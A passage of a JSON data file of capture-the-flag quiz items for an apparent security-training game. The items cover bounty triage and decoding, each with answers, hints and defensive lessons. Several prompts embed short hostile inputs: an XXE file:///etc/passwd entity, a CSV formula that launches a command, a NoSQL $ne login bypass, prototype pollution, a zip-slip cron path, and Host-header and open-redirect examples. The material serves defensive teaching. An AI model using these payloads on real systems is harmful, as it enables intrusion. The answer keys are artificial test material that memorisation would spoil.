      "prompt": "Bounty Report #B-05: Automated triage spotted a live cloud storage secret key embedded inside \"/static/app.bundle.js\". What is the FIRST mandatory incident action BEFORE pushing a code cleanup commit?",
      "answers": [
        "revoke",
        "rotate",
        "revoke and rotate",
        "rotate key",
        "revoke key"
      ],
      "hint": "6-letter word: Immediately ______ / rotate the exposed key.",
      "toolHint": "bounties",
      "lesson": "Git history and CDN caches preserve leaked keys forever — always revoke and rotate credentials first, then remove from code & move server-side."
    },
    {
      "num": 141,
      "id": "CTF-141",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #06: Web Cache Poisoning Header Audit",
      "prompt": "Bounty Report #B-06: A CDN caches a page keyed only by URL path, while the backend reflects unkeyed header \"X-Forwarded-Host\" into a <script src> tag, poisoning every visitor. What is this 3-word attack class?",
      "answers": [
        "web cache poisoning",
        "cache poisoning"
      ],
      "hint": "Three words: Web _____ Poisoning.",
      "toolHint": "bounties",
      "lesson": "Ignore unkeyed forwarding headers in HTML link generation or include them explicitly in the CDN cache key."
    },
    {
      "num": 142,
      "id": "CTF-142",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #07: Race Condition (TOCTOU) Double-Spend",
      "prompt": "Bounty Report #B-07: Sending 20 concurrent HTTP/2 POST requests to \"/redeem-giftcard\" succeeds 6 times before the database updates \"used=true\". What database locking / concurrency control stops this TOCTOU race?",
      "answers": [
        "atomic transaction",
        "row lock",
        "select for update",
        "unique constraint",
        "transaction",
        "optimistic locking",
        "mutex"
      ],
      "hint": "Use an ______ transaction / SELECT FOR UPDATE row lock / unique constraint.",
      "toolHint": "bounties",
      "lesson": "Prevent financial race conditions with database-level unique constraints or atomic conditional UPDATE ... WHERE used=false."
    },
    {
      "num": 143,
      "id": "CTF-143",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #08: Dangerous CORS Reflection Combo",
      "prompt": "Bounty Report #B-08: An authenticated banking API reflects any attacker \"Origin\" header into \"Access-Control-Allow-Origin\" AND also returns which boolean CORS header that allows cross-origin cookie theft?",
      "answers": [
        "access-control-allow-credentials",
        "allow-credentials",
        "credentials"
      ],
      "hint": "Full header: Access-Control-Allow-___________: true",
      "toolHint": "bounties",
      "lesson": "Never reflect untrusted Origin headers when Access-Control-Allow-Credentials: true is enabled; compare against an exact allowlist."
    },
    {
      "num": 144,
      "id": "CTF-144",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #09: Mass Assignment Privilege Escalation",
      "prompt": "Bounty Report #B-09: Updating profile settings via PUT /api/user accepts extra JSON field {\"role\":\"admin\"} and binds it directly to the ORM model. Name this 2-word OWASP API vulnerability.",
      "answers": [
        "mass assignment",
        "bopla"
      ],
      "hint": "Two words: ____ Assignment (OWASP API3 BOPLA).",
      "toolHint": "bounties",
      "lesson": "Use strict allowlisted DTO schemas (e.g., Zod/Pydantic) on every API write endpoint instead of binding raw request bodies to models."
    },
    {
      "num": 145,
      "id": "CTF-145",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #10: XML External Entity (XXE) Remediation",
      "prompt": "Bounty Report #B-10: An invoice XML parser resolves \"<!ENTITY xxe SYSTEM 'file:///etc/passwd'>\". What 3-letter XML feature must be disabled in the parser configuration to kill XXE completely?",
      "answers": [
        "dtd",
        "dtds",
        "external entities",
        "doctype"
      ],
      "hint": "3-letter acronym for Document Type Definition.",
      "toolHint": "bounties",
      "lesson": "Disable DTD / DOCTYPE declarations and external entity resolution in every XML parser — or migrate data APIs to strict JSON."
    },
    {
      "num": 146,
      "id": "CTF-146",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #11: Second-Order SQL Injection Trace",
      "prompt": "Bounty Report #B-11: A signup form safely stores username \"admin'--\" via parameterized SQL, but a nightly reporting job concatenates that stored username into raw SQL. What single coding rule stops BOTH first-order and second-order SQLi?",
      "answers": [
        "parameterized queries",
        "prepared statements",
        "parameterized",
        "bind parameters"
      ],
      "hint": "Use _____________ queries / prepared statements everywhere — even on DB-sourced values.",
      "toolHint": "bounties",
      "lesson": "Treat data read back from your own database as untrusted; use parameterized queries on every SQL statement without exception."
    },
    {
      "num": 147,
      "id": "CTF-147",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #12: Prototype Pollution Hardening (JS/Node)",
      "prompt": "Bounty Report #B-12: A recursive JSON merge utility lets attackers inject {\"__proto__\":{\"isAdmin\":true}}, polluting Object.prototype across the Node.js process. Which JS method creates a dictionary with NO prototype chain?",
      "answers": [
        "object.create(null)",
        "map",
        "new map()"
      ],
      "hint": "JavaScript built-in: Object.create(____) (or Map).",
      "toolHint": "bounties",
      "lesson": "Reject __proto__, constructor, and prototype keys during recursive merges and store untrusted lookup dictionaries in Map or Object.create(null)."
    },
    {
      "num": 148,
      "id": "CTF-148",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #13: SSRF DNS Rebinding Mitigation",
      "prompt": "Bounty Report #B-13: An SSRF filter resolves a domain once (public IP passes), then fetch() resolves it a second time 10ms later to 127.0.0.1 (TTL=0). How do you defeat DNS rebinding cleanly?",
      "answers": [
        "pin ip",
        "connect by ip",
        "validate resolved ip",
        "ip pinning",
        "resolve once"
      ],
      "hint": "Resolve DNS once, verify the IP is not private/loopback, and ___/connect directly to that validated IP.",
      "toolHint": "bounties",
      "lesson": "Pin the verified public IP directly in the outbound socket/dispatcher and block redirects to RFC1918/link-local/loopback CIDR ranges."
    },
    {
      "num": 149,
      "id": "CTF-149",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #14: Live CVSS v3.1 Base Score Triage",
      "prompt": "Bounty Report #B-14: Use TerminalDeck's built-in CVSS calculator (\"cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H\") for an unauthenticated remote code execution vulnerability. Submit the exact numeric Base Score (e.g. 9.8).",
      "answers": [
        "9.8",
        "9.8 critical",
        "critical 9.8"
      ],
      "hint": "Run built-in tool: cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
      "toolHint": "cvss",
      "lesson": "Accurate CVSS v3.1 scoring aligns bounty payouts, SLA patch deadlines, and executive risk communication cleanly."
    },
    {
      "num": 150,
      "id": "CTF-150",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #15: Constant-Time HMAC Verification + World Key",
      "prompt": "Bounty Report #B-15: Comparing HMAC/API secrets with \"===\" leaks timing byte-by-byte. Decode the bounty verification artifact \"VUh7WExNSEdaTUdfR1JOVl9MUH0=\" (b64dec -> atbash) to confirm constant-time security!",
      "answers": [
        "fs{constant_time_ok}",
        "constant_time_ok"
      ],
      "hint": "Run built-in tools: b64dec <token> -> atbash <output>",
      "toolHint": "b64dec",
      "lesson": "Always verify HMAC signatures and secret tokens with crypto.timingSafeEqual() to eliminate timing side-channel leaks."
    },
    {
      "num": 151,
      "id": "CTF-151",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #16: Clickjacking Framing Defense",
      "prompt": "Bounty Report #B-16: An attacker embeds a fintech account-deletion page inside an invisible <iframe> to trick users into clicking \"Delete Account\". Which CSP directive (frame-_________) blocks all cross-origin framing?",
      "answers": [
        "frame-ancestors",
        "frame-ancestors none",
        "x-frame-options"
      ],
      "hint": "CSP directive starting with frame-...",
      "toolHint": "bounties",
      "lesson": "Set Content-Security-Policy: frame-ancestors 'none' alongside X-Frame-Options: DENY on all sensitive pages."
    },
    {
      "num": 152,
      "id": "CTF-152",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #17: Exposed .git/HEAD Repository Leak",
      "prompt": "Bounty Report #B-17: Visiting https://shop.example/.git/HEAD returns \"ref: refs/heads/main\", letting anyone dump the full private source code. What web server rule immediately seals this exposure?",
      "answers": [
        "deny .git",
        "block .git",
        "404",
        "403",
        "remove .git"
      ],
      "hint": "Deny/block public HTTP access to dot-directories (/.git) and never deploy .git folders to webroot.",
      "toolHint": "bounties",
      "lesson": "Configure Nginx/Apache to deny all hidden dotfiles (/\\.) and deploy clean build artifacts without .git history."
    },
    {
      "num": 153,
      "id": "CTF-153",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #18: Missing Cookie HttpOnly Flag",
      "prompt": "Bounty Report #B-18: A session cookie lacks a critical flag, allowing any XSS script to read it via document.cookie. Name this 8-letter cookie security attribute.",
      "answers": [
        "httponly"
      ],
      "hint": "8-letter cookie flag combining HTTP + Only.",
      "toolHint": "bounties",
      "lesson": "Mark all authentication cookies HttpOnly; Secure; SameSite=Lax (or Strict) so JavaScript can never exfiltrate them."
    },
    {
      "num": 154,
      "id": "CTF-154",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #19: CSRF SameSite Cookie Attribute",
      "prompt": "Bounty Report #B-19: A cross-site POST form silently triggers an email change because the session cookie is sent on third-party requests. Which 8-letter cookie attribute (Strict/Lax) blocks cross-site CSRF cookies?",
      "answers": [
        "samesite",
        "samesite=strict",
        "samesite=lax"
      ],
      "hint": "8-letter attribute: Same____.",
      "toolHint": "bounties",
      "lesson": "Combine SameSite=Lax/Strict cookies with server-validated synchronizer CSRF tokens for layered anti-CSRF defense."
    },
    {
      "num": 155,
      "id": "CTF-155",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #20: Sensitive Data in URL Query String",
      "prompt": "Bounty Report #B-20: Password reset tokens appear in \"/reset?token=secret123\", leaking via browser history, server logs, and Referer headers. Which HTTP method & location should carry secrets instead of GET query strings?",
      "answers": [
        "post body",
        "post",
        "header",
        "authorization header"
      ],
      "hint": "Send tokens inside a ____ body or Authorization header, never in URL query params.",
      "toolHint": "bounties",
      "lesson": "URL query parameters are logged in proxies, CDNs, and Referer headers; pass credentials exclusively in POST bodies or headers."
    },
    {
      "num": 156,
      "id": "CTF-156",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #21: Open Redirect Phishing Pivot",
      "prompt": "Bounty Report #B-21: Visiting \"/logout?next=https://evil.tld\" redirects victims smoothly from a trusted domain to a credential harvester. What path format should \"?next=\" restrict redirects to?",
      "answers": [
        "relative path",
        "relative",
        "same-origin",
        "allowlist"
      ],
      "hint": "Allow only ________ paths starting with a single \"/\" (rejecting \"//evil.tld\" and full external URLs).",
      "toolHint": "bounties",
      "lesson": "Validate redirect destinations against strict relative paths or an explicit domain allowlist to stop open-redirect phishing."
    },
    {
      "num": 157,
      "id": "CTF-157",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #22: Password Reset Token Entropy",
      "prompt": "Bounty Report #B-22: Password reset codes are 4-digit numbers (0000–9999) with no rate limit, crackable in under 2 seconds. Name the cryptographic generator requirement (CS____) needed for unguessable tokens.",
      "answers": [
        "csprng",
        "randombytes",
        "cryptographically secure"
      ],
      "hint": "6-letter acronym: Cryptographically Secure Pseudo-Random Number Generator.",
      "toolHint": "bounties",
      "lesson": "Generate reset tokens with >= 128 bits from a CSPRNG (crypto.randomBytes), expire in 15 minutes, and rate-limit strictly."
    },
    {
      "num": 158,
      "id": "CTF-158",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #23: Verbose Stack Trace Disclosure",
      "prompt": "Bounty Report #B-23: Triggering an invalid ID returns a full Node.js/Python stack trace showing internal file paths, ORM versions, and SQL snippets. What runtime mode must be disabled in production?",
      "answers": [
        "debug",
        "debug mode",
        "stack trace"
      ],
      "hint": "5-letter setting: DEBUG=false.",
      "toolHint": "bounties",
      "lesson": "Disable debug mode in production; log detailed traces server-side while returning generic sanitized error IDs to clients."
    },
    {
      "num": 159,
      "id": "CTF-159",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #24: Account Enumeration via Login Errors",
      "prompt": "Bounty Report #B-24: /login replies \"User not found\" vs \"Wrong password\", allowing attackers to harvest valid customer emails. What should the API return for BOTH cases?",
      "answers": [
        "generic error",
        "invalid credentials",
        "same message",
        "generic message"
      ],
      "hint": "Return one _______ message like \"Invalid credentials\" with uniform timing.",
      "toolHint": "bounties",
      "lesson": "Uniform generic authentication errors and consistent hashing latency prevent automated account enumeration."
    },
    {
      "num": 160,
      "id": "CTF-160",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #25: Missing Rate Limit on OTP Verification",
      "prompt": "Bounty Report #B-25: A 6-digit login OTP allows unlimited guesses without lockout. What defensive control limits failed attempts per IP and account to stop brute-force guessing?",
      "answers": [
        "rate limiting",
        "rate limit",
        "lockout",
        "throttling"
      ],
      "hint": "Two words: ____ Limiting (plus exponential backoff / attempt cap).",
      "toolHint": "bounties",
      "lesson": "Cap OTP verification at 3–5 attempts per issued code, expire within 5 minutes, and apply per-account + per-IP rate limiting."
    },
    {
      "num": 161,
      "id": "CTF-161",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Codec & Crypto Lab",
      "title": "Base32 TOTP Seed Artifact Decode",
      "prompt": "Codec Lab -> An audit recovered a Base32-encoded defensive tag: \"IZJXWQSBKNCTGMS7KJCUCRCZPU======\". Use TerminalDeck's built-in \"b32dec\" tool to decode it!",
      "answers": [
        "fs{base32_ready}",
        "base32_ready"
      ],
      "hint": "Run built-in decoder: b32dec <string>",
      "toolHint": "b32dec",
      "lesson": "RFC 4648 Base32 is widely used for TOTP authenticator seeds, Tor onion addresses, and case-insensitive forensic tags."
    },
    {
      "num": 162,
      "id": "CTF-162",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Codec & Crypto Lab",
      "title": "ROT47 Obfuscated Config Recovery",
      "prompt": "Codec Lab -> A suspicious script obfuscated a service tag using ROT47: \"u$L#~%cf0r{tp#N\". Use TerminalDeck's built-in \"rot47\" tool to decode it!",
      "answers": [
        "fs{rot47_clear}",
        "rot47_clear"
      ],
      "hint": "Run built-in decoder: rot47 <string>",
      "toolHint": "rot47",
      "lesson": "ROT47 rotates all printable ASCII characters (33-126) by 47 positions and is its own inverse — decode cleanly offline in TTY0!"
    },
    {
      "num": 163,
      "id": "CTF-163",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Codec & Crypto Lab",
      "title": "Morse Code Covert Beacon Decode",
      "prompt": "Codec Lab -> Radio/DNS timing telemetry decoded to Morse: \"... .... .. . .-.. -.. / ..- .--.\". Use TerminalDeck's built-in \"morse-dec\" tool to recover the message!",
      "answers": [
        "shield up",
        "shieldup"
      ],
      "hint": "Run built-in decoder: morse-dec <morse>",
      "toolHint": "morse-dec",
      "lesson": "Built-in offline decoders eliminate the risk of pasting sensitive CTF or incident artifacts into untrusted web tools."
    },
    {
      "num": 164,
      "id": "CTF-164",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Codec & Crypto Lab",
      "title": "HTML Entity Escaped Payload Inspection",
      "prompt": "Codec Lab -> Inspect an HTML-entity-encoded tag captured in WAF logs: \"&#70;&#83;&#123;&#88;&#83;&#83;&#95;&#79;&#75;&#125;\". Run built-in \"htmldec\" to decode it safely!",
      "answers": [
        "fs{xss_ok}",
        "xss_ok"
      ],
      "hint": "Run built-in decoder: htmldec <entities>",
      "toolHint": "htmldec",
      "lesson": "Attackers mix decimal/hex HTML entities to slip past naive regex WAF filters; decode entities before signature analysis."
    },
    {
      "num": 165,
      "id": "CTF-165",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Codec & Crypto Lab",
      "title": "Magic Auto-Decoder Reconnaissance",
      "prompt": "Codec Lab -> Unknown encoded blob intercepted: \"NDY1MzdiNGQ0MTQ3NDk0MzVmNDM0ZjQ0NDU0Mzdk\". Test TerminalDeck's smart \"autodecode\" (or chain b64dec -> hex2txt) to unwrap it automatically!",
      "answers": [
        "fs{magic_codec}",
        "magic_codec"
      ],
      "hint": "Run: autodecode <blob> (or b64dec -> hex2txt)",
      "toolHint": "autodecode",
      "lesson": "Automated recursive decoding accelerates SOC alert triage when malware stacks multiple encodings together."
    },
    {
      "num": 166,
      "id": "CTF-166",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #26: Business Logic Negative Quantity Cart Bug",
      "prompt": "Bounty Report #B-26: Submitting {\"item\":\"laptop\",\"qty\":-5} to /api/cart credits $5,000 to the buyer's wallet. What server-side input rule fixes negative-quantity price manipulation?",
      "answers": [
        "positive integer",
        "validate quantity",
        "qty > 0",
        "schema validation",
        "unsigned integer"
      ],
      "hint": "Enforce strict server-side ________ integer validation (qty >= 1) and recalculate totals strictly on the server.",
      "toolHint": "bounties",
      "lesson": "Never trust client-computed prices or unvalidated numeric signs; enforce positive integer bounds and authoritative server pricing."
    },
    {
      "num": 167,
      "id": "CTF-167",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #27: Host Header Password Reset Poisoning",
      "prompt": "Bounty Report #B-27: Sending \"Host: attacker.tld\" on /forgot-password causes the server to email a reset link pointing to https://attacker.tld/reset?tok=.... How do you stop Host Header injection?",
      "answers": [
        "hardcode domain",
        "allowlist host",
        "configured base url",
        "server_name",
        "base url"
      ],
      "hint": "Generate email links from a hardcoded/configured ____ URL instead of req.headers.host.",
      "toolHint": "bounties",
      "lesson": "Always build password-reset and OAuth callback links from an explicit server config constant, never from client Host headers."
    },
    {
      "num": 168,
      "id": "CTF-168",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #28: Stored XSS via SVG File Upload",
      "prompt": "Bounty Report #B-28: Users can upload \".svg\" avatars served inline with Content-Type: image/svg+xml, allowing embedded <script> execution on your main domain. Which Content-Disposition value forces download instead of inline execution?",
      "answers": [
        "attachment",
        "content-disposition: attachment"
      ],
      "hint": "10-letter value: Content-Disposition: __________, or convert uploads to raster WebP/PNG on a separate sandbox domain.",
      "toolHint": "bounties",
      "lesson": "SVGs are executable XML documents — rasterize user avatars to PNG/WebP or serve uploads from an isolated sandbox domain with attachment headers."
    },
    {
      "num": 169,
      "id": "CTF-169",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #29: JWT Weak Secret Brute-Force Audit",
      "prompt": "Bounty Report #B-29: An HS256 JWT is signed with the dictionary word \"secret123\", allowing offline forging of admin tokens via hashcat. What minimum bit length should an HS256 signing key have (or switch to RS256/EdDSA)?",
      "answers": [
        "256",
        "256 bits",
        "32 bytes"
      ],
      "hint": "Matches the SHA-___ output size in bits.",
      "toolHint": "bounties",
      "lesson": "Use at least 256 bits (32 random CSPRNG bytes) for HS256 keys — or asymmetric RS256/EdDSA with rotating JWKS keys."
    },
    {
      "num": 170,
      "id": "CTF-170",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #30: API Excessive Data Exposure (OWASP API3)",
      "prompt": "Bounty Report #B-30: GET /api/public/comments returns full user objects including passwordHash, homeAddress, and mfaSecret, which the frontend merely hides in CSS. What defensive practice prevents this leak?",
      "answers": [
        "dto",
        "field allowlist",
        "serialization filter",
        "projection",
        "select specific fields"
      ],
      "hint": "Return explicit allowlisted ___ / response projections instead of raw ORM database entities.",
      "toolHint": "bounties",
      "lesson": "Never serialize raw database models straight to JSON; project only explicitly safe public fields in every API response."
    },
    {
      "num": 171,
      "id": "CTF-171",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #31: Broken Function Level Authorization (BFLA)",
      "prompt": "Bounty Report #B-31: A regular user discovers that sending DELETE /api/admin/users/42 works because the route only checked isAuthenticated() instead of checking admin role. Name this 4-letter OWASP API5 acronym.",
      "answers": [
        "bfla",
        "broken function level authorization"
      ],
      "hint": "Broken Function Level Authorization (4 letters).",
      "toolHint": "bounties",
      "lesson": "Enforce explicit role/capability RBAC middleware on every administrative route, defaulting to deny-by-default."
    },
    {
      "num": 172,
      "id": "CTF-172",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #32: CSV Formula Injection in Admin Exports",
      "prompt": "Bounty Report #B-32: A user sets their profile bio to \"=CMD|' /C calc'!A0\", which executes when staff open the exported CSV report in Excel. How do you neutralize CSV formula cells safely?",
      "answers": [
        "prefix single quote",
        "escape leading characters",
        "sanitize =",
        "quote prefix",
        "single quote"
      ],
      "hint": "Prefix any cell starting with =, +, -, or @ with a ______ quote (') or tab character.",
      "toolHint": "bounties",
      "lesson": "Neutralize leading =, +, -, @ characters in exported spreadsheets to stop client-side DDE/formula execution on analyst machines."
    },
    {
      "num": 173,
      "id": "CTF-173",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #33: Path Traversal Zip Slip Extraction",
      "prompt": "Bounty Report #B-33: Uploading a ZIP containing \"../../../../etc/cron.d/evil\" overwrites system files during extraction. Name this famous 2-word archive extraction vulnerability (___ Slip).",
      "answers": [
        "zip slip",
        "path traversal"
      ],
      "hint": "Two words: ___ Slip.",
      "toolHint": "bounties",
      "lesson": "Before writing any extracted archive entry, resolve its canonical realpath and verify path.startsWith(targetDir + path.sep)."
    },
    {
      "num": 174,
      "id": "CTF-174",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #34: NoSQL Operator Injection ($ne / $gt)",
      "prompt": "Bounty Report #B-34: Sending JSON {\"user\":\"admin\",\"pass\":{\"$ne\":\"\"}} to a MongoDB login endpoint bypasses authentication because raw req.body objects reach db.findOne(). What fix eliminates NoSQL operator injection?",
      "answers": [
        "type validation",
        "cast to string",
        "schema validation",
        "strip $",
        "zod"
      ],
      "hint": "Enforce strict string ____ validation (e.g. typeof pass === \"string\" / Zod schema) so objects like {$ne:\"\"} are rejected.",
      "toolHint": "bounties",
      "lesson": "Strictly validate primitive scalar types (string/number) on all incoming JSON fields before passing values to NoSQL queries."
    },
    {
      "num": 175,
      "id": "CTF-175",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #35: Unvalidated Webhook Signature Spoofing",
      "prompt": "Bounty Report #B-35: A payment webhook endpoint \"/api/stripe-hook\" marks orders paid without checking the Stripe-Signature header, letting anyone forge free orders. What cryptographic tag verifies webhook authenticity?",
      "answers": [
        "hmac",
        "hmac-sha256",
        "signature verification"
      ],
      "hint": "4-letter keyed hash message authentication code (____-SHA256) verified over the raw request body.",
      "toolHint": "bounties",
      "lesson": "Verify raw-body HMAC signatures with constant-time comparison and timestamp replay tolerance on every inbound webhook."
    },
    {
      "num": 176,
      "id": "CTF-176",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #36: SSRF via PDF / Headless Chrome HTML-to-PDF",
      "prompt": "Bounty Report #B-36: An invoice generator renders user HTML inside Headless Chrome, allowing <iframe src=\"file:///etc/passwd\"> to appear inside the downloaded PDF. What Chrome flag/network control isolates PDF workers?",
      "answers": [
        "network isolation",
        "disable file access",
        "sandbox",
        "block local file",
        "egress firewall"
      ],
      "hint": "Run HTML-to-PDF inside an isolated _______ / container with zero internal network egress and no file:// access.",
      "toolHint": "bounties",
      "lesson": "HTML-to-PDF renderers execute arbitrary HTML/JS — isolate them in egress-blocked, non-privileged ephemeral sandboxes."
    },
    {
      "num": 177,
      "id": "CTF-177",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Codec & Crypto Lab",
      "title": "Vigenere Cipher Decryption Lab",
      "prompt": "Codec Lab -> Intercepted insider note encrypted via Vigenere cipher with key \"CYBER\": \"YFJXVJYUHVHCOWV\". Use built-in \"vigenere-dec CYBER <text>\" to decrypt!",
      "answers": [
        "whitehatdefense",
        "fs{whitehatdefense}"
      ],
      "hint": "Run built-in tool: vigenere-dec CYBER <ciphertext>",
      "toolHint": "vigenere-dec",
      "lesson": "Polyalphabetic Vigenere ciphers defeat single-shift Caesar guessing, yet fall quickly once key length and frequency patterns are analyzed."
    },
    {
      "num": 178,
      "id": "CTF-178",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Codec & Crypto Lab",
      "title": "Repeating-Key XOR Stream Recovery",
      "prompt": "Codec Lab -> Malware config XORed with repeating ASCII key \"KEY\": \"0d 16 22 06 10 15 1f 0c 06 13 0a 0b 14 0a 12 36\". Decrypt using TerminalDeck's built-in \"xor KEY <hex>\" command!",
      "answers": [
        "fs{multi_xor_ok}",
        "multi_xor_ok"
      ],
      "hint": "Run built-in tool: xor KEY <hex bytes>",
      "toolHint": "xor",
      "lesson": "Repeating-key XOR is common in commodity malware configs and loaders; use built-in hex/ASCII XOR tooling to extract IOCs fast."
    },
    {
      "num": 179,
      "id": "CTF-179",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Codec & Crypto Lab",
      "title": "ASCII Decimal Array Reconstruction",
      "prompt": "Codec Lab -> Obfuscated JavaScript String.fromCharCode() array captured in WAF alert: \"70 83 123 68 69 67 95 79 75 125\". Use built-in \"dec2txt\" to inspect the payload!",
      "answers": [
        "fs{dec_ok}",
        "dec_ok"
      ],
      "hint": "Run built-in tool: dec2txt 70 83 123 68 69 67 95 79 75 125",
      "toolHint": "dec2txt",
      "lesson": "Attackers hide XSS and dropper strings inside decimal char-code arrays to dodge literal string rules — decode cleanly with dec2txt."
    },
    {
      "num": 180,
      "id": "CTF-180",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Codec & Crypto Lab",
      "title": "URL + Base64 Double-Decode Triage",
      "prompt": "Codec Lab -> Suspicious OAuth state parameter intercepted: \"%52%6C%4E%37%54%30%46%56%56%45%68%66%51%30%78%46%51%55%35%39\". Chain \"urldec\" -> \"b64dec\" (or \"autodecode\") to inspect it safely!",
      "answers": [
        "fs{oauth_clean}",
        "oauth_clean"
      ],
      "hint": "Run: urldec <str> -> b64dec <out> (or autodecode <str>)",
      "toolHint": "urldec",
      "lesson": "OAuth state parameters frequently wrap Base64 inside URL percent-encoding; inspecting them reveals CSRF/open-redirect tampering."
    },
    {
      "num": 181,
      "id": "CTF-181",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #37: HTTP Request Smuggling (CL.TE Desync)",
      "prompt": "Bounty Report #B-37: A front-end proxy honors Content-Length while the back-end honors Transfer-Encoding: chunked, letting attackers smuggle a second request into another user's socket. What modern protocol eliminates classic HTTP/1.1 CL.TE smuggling end-to-end?",
      "answers": [
        "http/2",
        "http2",
        "h2"
      ],
      "hint": "Binary framed HTTP version (HTTP/_) used end-to-end without HTTP/1.1 downgrade.",
      "toolHint": "bounties",
      "lesson": "Use HTTP/2 end-to-end where possible, reject ambiguous requests containing both Content-Length and Transfer-Encoding, and normalize headers."
    },
    {
      "num": 182,
      "id": "CTF-182",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #38: OAuth PKCE Missing Code-Interception Defense",
      "prompt": "Bounty Report #B-38: A mobile app uses OAuth Authorization Code flow without PKCE, allowing a rogue local app on Android/iOS to hijack the custom URI scheme callback code. What 4-letter RFC 7636 extension stops code interception?",
      "answers": [
        "pkce",
        "s256"
      ],
      "hint": "Proof Key for Code Exchange (4 letters, using S256 challenge).",
      "toolHint": "bounties",
